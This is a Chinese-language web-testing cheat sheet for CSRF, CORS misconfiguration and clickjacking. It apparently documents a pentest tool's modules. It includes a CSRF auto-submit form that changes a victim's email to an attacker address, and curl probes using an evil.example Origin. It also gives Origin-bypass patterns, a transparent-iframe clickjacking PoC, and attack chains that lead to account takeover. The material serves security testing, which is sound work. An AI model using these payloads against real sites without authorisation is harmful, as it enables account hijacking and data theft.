# CSRF / CORS / 点击劫持

## 1. CSRF
- 找敏感操作：改密、改邮箱、转账、下单、绑定手机、删除账号、发帖、创建 API Key。
- 判据：POST 状态变更接口不使用 CSRF token、或 token 未绑定会话/可预测/可复用；Cookie 无 `SameSite=Lax/Strict`。
- PoC（HTML 自动提交表单）：
```html
<form action="https://target/api/email" method="POST">
  <input name="email" value="attacker@example.com">
</form>
<script>document.forms[0].submit()</script>
```
- JSON 接口：用 `form` 不可发 JSON → 测 `text/plain` + 冗余字段（CORS/CSRF 组合）；或方法覆盖 `_method=POST`；
- 检查 `Origin` / `Referer` 校验是否生效：带 `Origin: https://evil.example` 是否仍 200；
- 删除 token 参数 / 用另一个会话的 token / 复用旧 token。

## 2. CORS 配置错误
- 测试：`curl -s -I -H "Origin: https://evil.example" http://target/api/me` 看 `Access-Control-Allow-Origin` 是否反射该 Origin 且 `Access-Control-Allow-Credentials: true`。
- 绕过正则：`Origin: https://evil.example` 的 `target.com.evil.example`、`evil.target.com`、`null`。
- 预检：`OPTIONS /api/me -H "Origin: https://evil.example" -H "Access-Control-Request-Method: GET"`
- 判据：ACAO 反射 + ACAC true → 可跨域读取响应（POC JS `fetch(...,{credentials:'include'})`）。

## 3. 点击劫持
- 目标页面无 `X-Frame-Options` 与 CSP `frame-ancestors` → 可被 iframe 嵌入。
- PoC：`<iframe src="https://target" style="position:absolute;opacity:0.1;width:100%;height:100%">` + 诱导按钮。
- 检查：`curl -sI https://target` 是否含 `X-Frame-Options: DENY/SAMEORIGIN`；CSP 是否含 `frame-ancestors 'none'`。

## 4. 本项目检测
- `nv_attack tool=csrf args=["https://target/page","--json"]`（找 POST 表单无 token）
- `nv_attack tool=headers args=["https://target","--json"]`（CORS 反射 / Cookie flag / 安全头）
- 判据：CSRF 表单候选 / CORS 反射 `findings` 命中。

## 5. 联合链
- CSRF + CORS：CORS 反射泄露响应；CSRF 状态变更。
- 自 XSS → CSRF token 读取 → 提交 → ATO。
- 存储型 XSS 在管理后台触发 → 用管理员会话执行 CSRF 改密。
